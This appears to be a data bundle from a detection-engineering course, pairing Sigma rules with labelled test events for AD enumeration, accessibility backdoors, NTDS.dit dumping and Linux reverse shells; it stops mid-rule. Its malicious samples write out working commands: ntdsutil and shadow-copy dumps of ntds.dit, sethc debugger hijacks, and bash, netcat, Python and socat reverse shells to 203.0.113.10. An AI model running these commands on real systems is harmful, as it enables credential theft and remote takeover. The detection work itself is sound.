  {"_expect": true, "_note": "A beacon copied into a user profile and named Code.exe opens a mojo pipe", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\mojo.5688.8052.35780273329370473a0", "Image": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\Code.exe"}
]
`}],"deeper/ldap-recon":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`AdFind enumeration`,rule:`title: AdFind enumeration
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\AdFind.exe'
    CommandLine|contains: 'objectcategory=computer'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker lists every computer object with AdFind", "Image": "C:\\\\Users\\\\Public\\\\AdFind.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "AdFind.exe -f \\"objectcategory=computer\\" -csv name operatingSystem"},
  {"_expect": true, "_note": "The same attacker renames AdFind and dumps domain trusts", "Image": "C:\\\\ProgramData\\\\af.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "af.exe -gcb -sc trustdmp"},
  {"_expect": true, "_note": "The attacker lists accounts with adminCount set", "Image": "C:\\\\ProgramData\\\\af.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "af.exe -sc admincountdmp"},
  {"_expect": true, "_note": "An attacker runs SharpHound with every collection method", "Image": "C:\\\\Users\\\\jsmith\\\\AppData\\\\Local\\\\Temp\\\\sh.exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "CommandLine": "sh.exe -c All --zipfilename ws05.zip"},
  {"_expect": false, "_note": "The helpdesk looks up one user's mail address with AdFind", "Image": "C:\\\\Tools\\\\AdFind.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "AdFind.exe -b dc=contoso,dc=com -f \\"samaccountname=amoss\\" mail"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`AD enumeration with AdFind or SharpHound`,rule:`title: AD enumeration with AdFind or SharpHound
id: 6b2d9f41-3e7c-4a58-9c0d-8e1f5a7b2c63
logsource:
  product: windows
  category: process_creation
detection:
  selection_adfind:
    CommandLine|contains:
      - '-f "objectcategory='
      - '-f objectcategory='
      - '-f "(objectcategory='
      - '-f (objectcategory='
      - '-sc trustdmp'
      - '-sc dclist'
      - '-sc admincountdmp'
      - 'domainlist'
      - 'gpodmp'
      - 'subnetdmp'
      - 'computers_pwdnotreqd'
  selection_sharphound:
    CommandLine|contains:
      - ' -c All'
      - ' --CollectionMethods All'
      - ' -c DCOnly'
      - ' --CollectionMethods DCOnly'
      - 'Invoke-BloodHound'
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[`title: Contoso identity team's nightly AdFind report
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 6b2d9f41-3e7c-4a58-9c0d-8e1f5a7b2c63 # AD enumeration with AdFind or SharpHound
  selection:
    ParentImage: 'C:\\Program Files\\Contoso\\IdReports\\runreport.exe'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker lists every computer object with AdFind", "Image": "C:\\\\Users\\\\Public\\\\AdFind.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "AdFind.exe -f \\"objectcategory=computer\\" -csv name operatingSystem"},
  {"_expect": true, "_note": "An attacker lists every user, with the filter in brackets", "Image": "C:\\\\Users\\\\Public\\\\AdFind.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "AdFind.exe -f (objectcategory=person)"},
  {"_expect": true, "_note": "The same attacker renames AdFind and dumps domain trusts", "Image": "C:\\\\ProgramData\\\\af.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "af.exe -gcb -sc trustdmp"},
  {"_expect": true, "_note": "The attacker lists accounts with adminCount set", "Image": "C:\\\\ProgramData\\\\af.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "af.exe -sc admincountdmp"},
  {"_expect": true, "_note": "An attacker runs SharpHound with every collection method", "Image": "C:\\\\Users\\\\jsmith\\\\AppData\\\\Local\\\\Temp\\\\sh.exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "CommandLine": "sh.exe -c All --zipfilename ws05.zip"},
  {"_expect": false, "_note": "The helpdesk looks up one user's mail address with AdFind", "Image": "C:\\\\Tools\\\\AdFind.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "AdFind.exe -b dc=contoso,dc=com -f \\"samaccountname=amoss\\" mail"},
  {"_expect": false, "_note": "The identity team's nightly report lists stale computer objects", "Image": "C:\\\\Tools\\\\AdFind.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\IdReports\\\\runreport.exe", "CommandLine": "AdFind.exe -f \\"objectcategory=computer\\" lastLogonTimestamp -csv"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`ldap-client-traces`,text:`LDAP client traces`},title:`LDAP search for roastable or privileged accounts`,rule:`title: LDAP search for roastable or privileged accounts
logsource:
  product: windows
  service: ldap
detection:
  selection:
    EventID: 30
    SearchFilter|contains:
      - '(userAccountControl:1.2.840.113556.1.4.803:=4194304)'
      - '(adminCount=1)'
      - 'ms-MCS-AdmPwd'
      - 'msDS-AllowedToDelegateTo'
      - 'msDS-AllowedToActOnBehalfOfOtherIdentity'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A collector searches for accounts that skip Kerberos pre-authentication", "EventID": 30, "SearchFilter": "(&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304))", "ProcessId": 6120},
  {"_expect": true, "_note": "A collector searches for accounts with constrained delegation", "EventID": 30, "SearchFilter": "(msDS-AllowedToDelegateTo=*)", "ProcessId": 6120},
  {"_expect": false, "_note": "Outlook looks up a colleague's address", "EventID": 30, "SearchFilter": "(&(objectClass=user)(mail=amoss@contoso.com))", "ProcessId": 4410}
]
`}],"deeper/accessibility-features":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Accessibility binary debugger set`,rule:`title: Accessibility binary debugger set
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|endswith:
      - '\\Image File Execution Options\\sethc.exe\\Debugger'
      - '\\Image File Execution Options\\utilman.exe\\Debugger'
  condition: selection
level: critical
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An operator points sticky keys at cmd with reg add", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\sethc.exe\\\\Debugger", "Details": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": true, "_note": "An operator points the Ease of Access button at PowerShell", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\utilman.exe\\\\Debugger", "Details": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe"},
  {"_expect": true, "_note": "An operator hijacks the on-screen keyboard instead", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\osk.exe\\\\Debugger", "Details": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": true, "_note": "An operator hijacks the Windows+P display switcher, which opens from the logon screen", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\regedit.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\DisplaySwitch.exe\\\\Debugger", "Details": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": false, "_note": "A developer attaches the Visual Studio debugger to their own service", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\regedit.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\contososvc.exe\\\\Debugger", "Details": "vsjitdebugger.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Accessibility binary debugger set`,rule:`title: Accessibility binary debugger set
id: 8c4f2d19-6a3e-4b07-9e51-7d2a0c6f8b14
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|endswith:
      - '\\Image File Execution Options\\sethc.exe\\Debugger'
      - '\\Image File Execution Options\\utilman.exe\\Debugger'
      - '\\Image File Execution Options\\osk.exe\\Debugger'
      - '\\Image File Execution Options\\Magnify.exe\\Debugger'
      - '\\Image File Execution Options\\Narrator.exe\\Debugger'
      - '\\Image File Execution Options\\DisplaySwitch.exe\\Debugger'
      - '\\Image File Execution Options\\AtBroker.exe\\Debugger'
      - '\\Image File Execution Options\\HelpPane.exe\\Debugger'
  condition: selection
level: critical
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An operator points sticky keys at cmd with reg add", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\sethc.exe\\\\Debugger", "Details": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": true, "_note": "An operator points the Ease of Access button at PowerShell", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\utilman.exe\\\\Debugger", "Details": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe"},
  {"_expect": true, "_note": "An operator hijacks the on-screen keyboard instead", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\osk.exe\\\\Debugger", "Details": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": true, "_note": "An operator hijacks the Windows+P display switcher, which opens from the logon screen", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\regedit.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\DisplaySwitch.exe\\\\Debugger", "Details": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": true, "_note": "An operator sets the debugger in the 32-bit view of the key", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\SysWOW64\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\WOW6432Node\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\Magnify.exe\\\\Debugger", "Details": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": false, "_note": "A developer attaches the Visual Studio debugger to their own service", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\regedit.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\contososvc.exe\\\\Debugger", "Details": "vsjitdebugger.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`replacing-the-binary`,text:`Replacing the binary`},title:`Accessibility backdoor used at the logon screen`,rule:`title: Accessibility backdoor used at the logon screen
logsource:
  product: windows
  category: process_creation
detection:
  selection_debugger:
    ParentImage|endswith: '\\winlogon.exe'
    Image|endswith:
      - '\\cmd.exe'
      - '\\powershell.exe'
      - '\\pwsh.exe'
      - '\\rundll32.exe'
      - '\\mshta.exe'
  selection_replaced:
    Image|endswith:
      - '\\sethc.exe'
      - '\\utilman.exe'
      - '\\osk.exe'
      - '\\Magnify.exe'
      - '\\Narrator.exe'
      - '\\DisplaySwitch.exe'
      - '\\AtBroker.exe'
      - '\\HelpPane.exe'
    OriginalFileName:
      - 'Cmd.Exe'
      - 'PowerShell.EXE'
  condition: 1 of selection_*
level: critical
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Shift pressed five times at the logon screen starts cmd through the debugger value", "ParentImage": "C:\\\\Windows\\\\System32\\\\winlogon.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "CommandLine": "C:\\\\Windows\\\\System32\\\\cmd.exe C:\\\\Windows\\\\System32\\\\sethc.exe", "User": "NT AUTHORITY\\\\SYSTEM"},
  {"_expect": true, "_note": "A cmd.exe copied over sethc.exe starts from the logon screen", "ParentImage": "C:\\\\Windows\\\\System32\\\\winlogon.exe", "Image": "C:\\\\Windows\\\\System32\\\\sethc.exe", "OriginalFileName": "Cmd.Exe", "CommandLine": "sethc.exe", "User": "NT AUTHORITY\\\\SYSTEM"},
  {"_expect": false, "_note": "A user turns on sticky keys at the logon screen on an untouched host", "ParentImage": "C:\\\\Windows\\\\System32\\\\winlogon.exe", "Image": "C:\\\\Windows\\\\System32\\\\sethc.exe", "OriginalFileName": "sethc.exe", "CommandLine": "sethc.exe", "User": "NT AUTHORITY\\\\SYSTEM"},
  {"_expect": false, "_note": "A user opens the on-screen keyboard from the Start menu", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\osk.exe", "OriginalFileName": "osk.exe", "CommandLine": "\\"C:\\\\Windows\\\\System32\\\\osk.exe\\"", "User": "CONTOSO\\\\alice"}
]
`}],"deeper/ntds":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`NTDS.dit dumped with ntdsutil`,rule:`title: NTDS.dit dumped with ntdsutil
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\ntdsutil.exe'
    CommandLine|contains: 'create full'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker dumps the database to a temp folder with ntdsutil install from media", "Image": "C:\\\\Windows\\\\System32\\\\ntdsutil.exe", "OriginalFileName": "ntdsutil.exe", "User": "CONTOSO\\\\jdoe", "CommandLine": "ntdsutil.exe \\"ac i ntds\\" \\"ifm\\" \\"create full C:\\\\Windows\\\\Temp\\\\x\\" q q"},
  {"_expect": true, "_note": "An attacker runs a renamed copy of ntdsutil from the public folder", "Image": "C:\\\\Users\\\\Public\\\\nu.exe", "OriginalFileName": "ntdsutil.exe", "User": "CONTOSO\\\\jdoe", "CommandLine": "nu.exe \\"activate instance ntds\\" ifm \\"create sysvol full C:\\\\Users\\\\Public\\\\x\\" q q"},
  {"_expect": true, "_note": "An attacker copies ntds.dit out of a fresh shadow copy with cmd", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "User": "CONTOSO\\\\jdoe", "CommandLine": "cmd.exe /c copy \\\\\\\\?\\\\GLOBALROOT\\\\Device\\\\HarddiskVolumeShadowCopy1\\\\Windows\\\\NTDS\\\\NTDS.dit C:\\\\Windows\\\\Temp\\\\n.dit"},
  {"_expect": true, "_note": "An attacker copies the locked database with esentutl and its VSS switch", "Image": "C:\\\\Windows\\\\System32\\\\esentutl.exe", "OriginalFileName": "esentutl.exe", "User": "CONTOSO\\\\jdoe", "CommandLine": "esentutl.exe /y /vss C:\\\\Windows\\\\NTDS\\\\ntds.dit /d C:\\\\Windows\\\\Temp\\\\n.dit"},
  {"_expect": false, "_note": "A domain admin removes a retired domain controller with ntdsutil metadata cleanup", "Image": "C:\\\\Windows\\\\System32\\\\ntdsutil.exe", "OriginalFileName": "ntdsutil.exe", "User": "CONTOSO\\\\adm-alice", "CommandLine": "ntdsutil.exe \\"metadata cleanup\\" \\"remove selected server DC03\\" q q"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`NTDS.dit copied from a domain controller`,rule:`title: NTDS.dit copied from a domain controller
id: c68120ef-adde-4a74-a824-db9845f5c95b
logsource:
  product: windows
  category: process_creation
detection:
  selection_ntdsutil_img:
    - Image|endswith: '\\ntdsutil.exe'
    - OriginalFileName: 'ntdsutil.exe'
  selection_ntdsutil_cli:
    CommandLine|contains: 'ifm'
  selection_path:
    CommandLine|contains:
      - '\\ntds\\ntds.dit'
      - 'GLOBALROOT\\Device\\HarddiskVolumeShadowCopy'
  condition: all of selection_ntdsutil_* or selection_path
level: high
`,pipelines:[],filters:[`title: Nightly AD install from media backup
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - c68120ef-adde-4a74-a824-db9845f5c95b # NTDS.dit copied from a domain controller
  selection:
    User: 'CONTOSO\\svc_adbackup'
    CommandLine|contains: ' full D:\\IFM\\'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker dumps the database to a temp folder with ntdsutil install from media", "Image": "C:\\\\Windows\\\\System32\\\\ntdsutil.exe", "OriginalFileName": "ntdsutil.exe", "User": "CONTOSO\\\\jdoe", "CommandLine": "ntdsutil.exe \\"ac i ntds\\" \\"ifm\\" \\"create full C:\\\\Windows\\\\Temp\\\\x\\" q q"},
  {"_expect": true, "_note": "An attacker runs a renamed copy of ntdsutil from the public folder", "Image": "C:\\\\Users\\\\Public\\\\nu.exe", "OriginalFileName": "ntdsutil.exe", "User": "CONTOSO\\\\jdoe", "CommandLine": "nu.exe \\"activate instance ntds\\" ifm \\"create sysvol full C:\\\\Users\\\\Public\\\\x\\" q q"},
  {"_expect": true, "_note": "An attacker copies ntds.dit out of a fresh shadow copy with cmd", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "User": "CONTOSO\\\\jdoe", "CommandLine": "cmd.exe /c copy \\\\\\\\?\\\\GLOBALROOT\\\\Device\\\\HarddiskVolumeShadowCopy1\\\\Windows\\\\NTDS\\\\NTDS.dit C:\\\\Windows\\\\Temp\\\\n.dit"},
  {"_expect": true, "_note": "An attacker copies the locked database with esentutl and its VSS switch", "Image": "C:\\\\Windows\\\\System32\\\\esentutl.exe", "OriginalFileName": "esentutl.exe", "User": "CONTOSO\\\\jdoe", "CommandLine": "esentutl.exe /y /vss C:\\\\Windows\\\\NTDS\\\\ntds.dit /d C:\\\\Windows\\\\Temp\\\\n.dit"},
  {"_expect": false, "_note": "A domain admin removes a retired domain controller with ntdsutil metadata cleanup", "Image": "C:\\\\Windows\\\\System32\\\\ntdsutil.exe", "OriginalFileName": "ntdsutil.exe", "User": "CONTOSO\\\\adm-alice", "CommandLine": "ntdsutil.exe \\"metadata cleanup\\" \\"remove selected server DC03\\" q q"},
  {"_expect": false, "_note": "The nightly AD backup task writes an install from media set to the backup volume", "Image": "C:\\\\Windows\\\\System32\\\\ntdsutil.exe", "OriginalFileName": "ntdsutil.exe", "User": "CONTOSO\\\\svc_adbackup", "CommandLine": "ntdsutil.exe \\"ac i ntds\\" \\"ifm\\" \\"create sysvol full D:\\\\IFM\\\\nightly\\" q q"},
  {"_expect": true, "_note": "An attacker who stole the backup account writes the dump to a temp folder", "Image": "C:\\\\Windows\\\\System32\\\\ntdsutil.exe", "OriginalFileName": "ntdsutil.exe", "User": "CONTOSO\\\\svc_adbackup", "CommandLine": "ntdsutil.exe \\"ac i ntds\\" \\"ifm\\" \\"create full C:\\\\Windows\\\\Temp\\\\x\\" q q"}
]
`}],"deeper/reverse-shells":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`matching-the-command-line`,text:`Matching the command line`},title:`Reverse shell command line`,rule:`title: Reverse shell command line
logsource:
  product: linux
  category: process_creation
detection:
  selection_devtcp:
    CommandLine|contains: 'bash -i >& /dev/tcp/'
  selection_nc_img:
    Image|endswith:
      - '/nc'
      - '/ncat'
      - '/netcat'
  selection_nc_flag:
    CommandLine|contains:
      - ' -e '
      - ' -c '
  selection_python:
    Image|contains: 'python'
    CommandLine|contains|all:
      - ' -c '
      - 'socket'
      - 'pty'
      - 'spawn'
      - '.connect'
  condition: selection_devtcp or all of selection_nc_* or selection_python
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A web shell runs the classic bash payload", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c bash -i >& /dev/tcp/203.0.113.10/443 0>&1"},
  {"_expect": true, "_note": "The same payload without the space after >&", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c bash -i >&/dev/tcp/203.0.113.10/443 0>&1"},
  {"_expect": true, "_note": "A file descriptor loop with exec, no -i at all", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c exec 5<>/dev/tcp/203.0.113.10/443; cat <&5 | while read line; do $line 2>&5 >&5; done"},
  {"_expect": true, "_note": "Traditional netcat with -e", "Image": "/usr/bin/nc", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "nc -e /bin/sh 203.0.113.10 443"},
  {"_expect": true, "_note": "Python with os.dup2 and subprocess instead of pty.spawn", "Image": "/usr/bin/python3", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "python3 -c import socket,subprocess,os;s=socket.socket();s.connect(('203.0.113.10',443));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(['/bin/sh','-i'])"},
  {"_expect": true, "_note": "socat with a pty, the attacker's favourite for a full terminal", "Image": "/usr/bin/socat", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "socat exec:bash -li,pty,stderr,setsid,sigint,sane tcp:203.0.113.10:443"},
  {"_expect": false, "_note": "A Docker health check tests the database port with /dev/tcp", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/containerd-shim-runc-v2", "User": "root", "CommandLine": "bash -c </dev/tcp/db.contoso.com/5432"},
  {"_expect": false, "_note": "An administrator checks a port with netcat", "Image": "/usr/bin/nc", "ParentImage": "/usr/bin/bash", "User": "alice", "CommandLine": "nc -zv db.contoso.com 5432"},
  {"_expect": false, "_note": "socat forwards a local port, no shell", "Image": "/usr/bin/socat", "ParentImage": "/usr/lib/systemd/systemd", "User": "root", "CommandLine": "socat TCP-LISTEN:8080,fork TCP:10.20.0.15:80"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-fixed-process-rule`,text:`The fixed process rule`},title:`Reverse shell command line`,rule:`title: Reverse shell command line
id: 4e9a2c71-5b8d-4f36-a0c2-7d1e3b6f9a52
logsource:
  product: linux
  category: process_creation
detection:
  selection_devtcp_path:
    CommandLine|contains:
      - '/dev/tcp/'
      - '/dev/udp/'
  selection_devtcp_io:
    CommandLine|contains:
      - '0>&1'
      - '<&'
      - 'exec '
  selection_nc_img:
    Image|endswith:
      - '/nc'
      - '/ncat'
      - '/netcat'
      - '/nc.traditional'
  selection_nc_flag:
    CommandLine|contains:
      - ' -e '
      - ' -c '
  selection_python_img:
    Image|contains: 'python'
  selection_python_socket:
    CommandLine|contains|all:
      - 'socket'
      - 'connect'
  selection_python_shell:
    CommandLine|contains:
      - 'pty'
      - 'dup2'
      - 'subprocess'
  selection_socat_img:
    Image|endswith: '/socat'
  selection_socat_exec:
    CommandLine|contains:
      - 'exec:'
      - 'system:'
  selection_interactive_img:
    Image|endswith:
      - '/sh'
      - '/bash'
      - '/dash'
  selection_interactive_flag:
    - CommandLine|endswith: ' -i'
    - CommandLine|contains: ' -i '
  selection_interactive_parent:
    - ParentImage|endswith:
        - '/perl'
        - '/nc'
        - '/ncat'
        - '/socat'
    - ParentImage|contains:
        - '/python'
        - '/php'
  condition: all of selection_devtcp_* or all of selection_nc_* or all of selection_python_* or all of selection_socat_* or all of selection_interactive_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A web shell runs the classic bash payload", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c bash -i >& /dev/tcp/203.0.113.10/443 0>&1"},
  {"_expect": true, "_note": "The same payload without the space after >&", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c bash -i >&/dev/tcp/203.0.113.10/443 0>&1"},
  {"_expect": true, "_note": "A file descriptor loop with exec, no -i at all", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c exec 5<>/dev/tcp/203.0.113.10/443; cat <&5 | while read line; do $line 2>&5 >&5; done"},
  {"_expect": true, "_note": "Traditional netcat with -e", "Image": "/usr/bin/nc", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "nc -e /bin/sh 203.0.113.10 443"},
  {"_expect": true, "_note": "Python with os.dup2 and subprocess instead of pty.spawn", "Image": "/usr/bin/python3", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "python3 -c import socket,subprocess,os;s=socket.socket();s.connect(('203.0.113.10',443));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(['/bin/sh','-i'])"},
  {"_expect": true, "_note": "socat with a pty, the attacker's favourite for a full terminal", "Image": "/usr/bin/socat", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "socat exec:bash -li,pty,stderr,setsid,sigint,sane tcp:203.0.113.10:443"},
  {"_expect": true, "_note": "A Perl script forks and starts an interactive shell on its socket", "Image": "/bin/sh", "ParentImage": "/usr/bin/perl", "User": "www-data", "CommandLine": "/bin/sh -i"},
  {"_expect": true, "_note": "socat runs bash -i, seen from the child's side", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/socat", "User": "www-data", "CommandLine": "bash -i"},
  {"_expect": false, "_note": "An administrator starts an interactive shell over SSH", "Image": "/usr/bin/bash", "ParentImage": "/usr/sbin/sshd", "User": "alice", "CommandLine": "bash -i"},
  {"_expect": false, "_note": "A Docker health check tests the database port with /dev/tcp", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/containerd-shim-runc-v2", "User": "root", "CommandLine": "bash -c </dev/tcp/db.contoso.com/5432"},
  {"_expect": false, "_note": "An administrator checks a port with netcat", "Image": "/usr/bin/nc", "ParentImage": "/usr/bin/bash", "User": "alice", "CommandLine": "nc -zv db.contoso.com 5432"},
  {"_expect": false, "_note": "socat forwards a local port, no shell", "Image": "/usr/bin/socat", "ParentImage": "/usr/lib/systemd/systemd", "User": "root", "CommandLine": "socat TCP-LISTEN:8080,fork TCP:10.20.0.15:80"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`shells-that-open-sockets`,text:`Shells that open sockets`},title:`Shell opened a network connection`,rule:`title: Shell opened a network connection
id: 7b3d5f08-1c6e-4a92-8e47-0d2c9f5a3b16
logsource:
  product: linux
  category: network_connection
detection:
  selection:
    Image|endswith:
      - '/bash'
      - '/ksh'
      - '/zsh'
  filter_main_local:
    DestinationIp:
      - '127.0.0.1'
      - '::1'
  condition: selection and not filter_main_local
level: high
`,pipelines:[],filters:[`title: Database port health checks
logsource:
  product: linux
  category: network_connection
filter:
  rules:
    - 7b3d5f08-1c6e-4a92-8e47-0d2c9f5a3b16 # Shell opened a network connection
  selection:
    Image: '/usr/bin/bash'
    DestinationIp: '10.20.0.15'
    DestinationPort: 5432
  condition: not selection
